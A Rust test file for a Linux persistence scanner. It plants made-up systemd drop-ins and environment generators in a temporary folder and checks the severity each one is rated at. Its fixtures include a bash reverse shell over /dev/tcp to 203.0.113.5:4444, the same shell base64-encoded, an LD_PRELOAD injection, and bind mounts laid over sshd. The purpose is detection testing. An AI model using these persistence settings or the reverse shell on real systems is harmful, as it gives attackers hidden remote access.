//! Drop-ins that change what a service runs without an `Exec` line: another root folder or image,
//! a file laid over a system program, another search path or PAM service, or commands fed to its
//! input. And the environment generators. Made-up files in a temporary folder.

use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

/// A computer with dpkg, which owns one drop-in.
fn computer(root: &Path) {
    write(root, "/var/lib/dpkg/info/base.list", "/etc/systemd/system/pkg.service.d/pkg.conf\n");
    write(
        root,
        "/var/lib/dpkg/status",
        "Package: base\nStatus: install ok installed\nVersion: 1\nArchitecture: amd64\n\n",
    );
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

/// The severity of the drop-in finding about `path`, if any.
fn level(report: &Report, path: &str) -> Option<Severity> {
    report
        .findings
        .iter()
        .filter(|f| f.rule == "PERS-SYSTEMD-DROPIN" && f.title.ends_with(path))
        .map(|f| f.severity)
        .max()
}

#[test]
fn a_drop_in_that_changes_what_runs_without_an_exec_line_is_medium() {
    for setting in [
        "RootDirectory=/srv/other",
        "RootImage=/srv/other.raw",
        "BindPaths=/srv/a:/srv/b",
        "BindReadOnlyPaths=/srv/a",
        "ExtensionImages=/srv/ext.raw",
        "ExtensionDirectories=/srv/ext",
        "ExecSearchPath=/srv/bin",
        "PAMName=other",
        "StandardInput=file:/srv/input",
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        computer(root);
        let path = "/etc/systemd/system/ssh.service.d/10-x.conf";
        write(root, path, &format!("[Service]\n{setting}\n"));
        assert_eq!(level(&scan(root), path), Some(Severity::Medium), "{setting}");
    }
}

#[test]
fn a_binding_over_a_system_program_or_from_a_folder_others_change_is_high() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    computer(root);
    let over = "/etc/systemd/system/ssh.service.d/10-bind.conf";
    write(root, over, "[Service]\nBindReadOnlyPaths=/srv/fake:/usr/sbin/sshd\n");
    let open = "/etc/systemd/system/cron.service.d/10-root.conf";
    write(root, open, "[Service]\nRootDirectory=/srv/open\n");
    fs::create_dir_all(root.join("srv/open")).expect("mkdir");
    fs::set_permissions(root.join("srv/open"), fs::Permissions::from_mode(0o777)).expect("chmod");
    let report = scan(root);
    assert_eq!(level(&report, over), Some(Severity::High));
    assert_eq!(level(&report, open), Some(Severity::High));
}

#[test]
fn the_text_fed_to_a_service_is_judged_as_commands_and_packages_stay_quiet() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    computer(root);
    let fed = "/etc/systemd/system/x.service.d/10-in.conf";
    write(root, fed, "[Service]\nStandardInputText=bash -i >& /dev/tcp/203.0.113.5/4444 0>&1\n");
    // the same base64 encoded
    let data = "/etc/systemd/system/y.service.d/10-in.conf";
    write(root, data, "[Service]\nStandardInputData=YmFzaCAtaSA+JiAvZGV2L3RjcC8yMDMuMC4xMTMuNS80NDQ0IDA+JjE=\n");
    write(root, "/etc/systemd/system/pkg.service.d/pkg.conf", "[Service]\nPAMName=login\n");
    let report = scan(root);
    assert_eq!(level(&report, fed), Some(Severity::Critical));
    assert_eq!(level(&report, data), Some(Severity::Critical));
    assert_eq!(level(&report, "/etc/systemd/system/pkg.service.d/pkg.conf"), None);
}

#[test]
fn environment_generators_are_read_as_generators() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    computer(root);
    let path = "/etc/systemd/system-environment-generators/50-x";
    write(root, path, "#!/bin/sh\necho LD_PRELOAD=/tmp/.x.so\n");
    let report = scan(root);
    assert!(
        report.findings.iter().any(|f| f.rule == "PERS-SYSTEMD-GENERATOR" && f.title.ends_with(path)),
        "{:?}",
        report.findings.iter().map(|f| &f.title).collect::<Vec<_>>()
    );
    // a baseline of 0.40.61 did not record them
    assert_eq!(scanner::baseline::newly_tracked_since(path), Some("0.40.62"));
    assert_eq!(scanner::baseline::newly_tracked_since("/etc/systemd/system-generators/x"), Some("0.7.0"));
}

#[test]
fn a_link_to_a_folder_others_change_is_judged_by_where_it_leads() {
    // the link itself lies in a root folder; where it leads everyone can write
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    computer(root);
    fs::create_dir_all(root.join("srv/open")).expect("mkdir");
    fs::set_permissions(root.join("srv/open"), fs::Permissions::from_mode(0o777)).expect("chmod");
    fs::create_dir_all(root.join("srv/links")).expect("mkdir");
    std::os::unix::fs::symlink("/srv/open", root.join("srv/links/open")).expect("link");
    let bind = "/etc/systemd/system/ssh.service.d/10-bind.conf";
    write(root, bind, "[Service]\nBindReadOnlyPaths=/srv/links/open:/srv/b\n");
    let rooted = "/etc/systemd/system/cron.service.d/10-root.conf";
    write(root, rooted, "[Service]\nRootDirectory=/srv/links/open\n");
    let report = scan(root);
    assert_eq!(level(&report, bind), Some(Severity::High));
    assert_eq!(level(&report, rooted), Some(Severity::High));
}

#[test]
fn mount_images_whole_system_folders_and_runtime_drop_ins_are_judged() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    computer(root);
    let image = "/etc/systemd/system/a.service.d/10-img.conf";
    write(root, image, "[Service]\nMountImages=/srv/x.raw:/srv/mnt\n");
    let image_over = "/etc/systemd/system/b.service.d/10-img.conf";
    write(root, image_over, "[Service]\nMountImages=/srv/x.raw:/usr/sbin\n");
    // a folder laid over the whole of /etc or /usr
    let etc = "/etc/systemd/system/c.service.d/10-bind.conf";
    write(root, etc, "[Service]\nBindPaths=/opt/e:/etc\n");
    let usr = "/etc/systemd/system/d.service.d/10-bind.conf";
    write(root, usr, "[Service]\nBindReadOnlyPaths=/opt/u:/usr/\n");
    // the same settings in the runtime folder, which no package fills
    let run = "/run/systemd/system/e.service.d/10-bind.conf";
    write(root, run, "[Service]\nBindPaths=/opt/e:/etc\n");
    let run_root = "/run/systemd/system/f.service.d/10-root.conf";
    write(root, run_root, "[Service]\nRootDirectory=/srv/other\n");
    let report = scan(root);
    assert_eq!(level(&report, image), Some(Severity::Medium));
    assert_eq!(level(&report, image_over), Some(Severity::High));
    assert_eq!(level(&report, etc), Some(Severity::High));
    assert_eq!(level(&report, usr), Some(Severity::High));
    assert_eq!(level(&report, run), Some(Severity::High));
    assert_eq!(level(&report, run_root), Some(Severity::Medium));
}
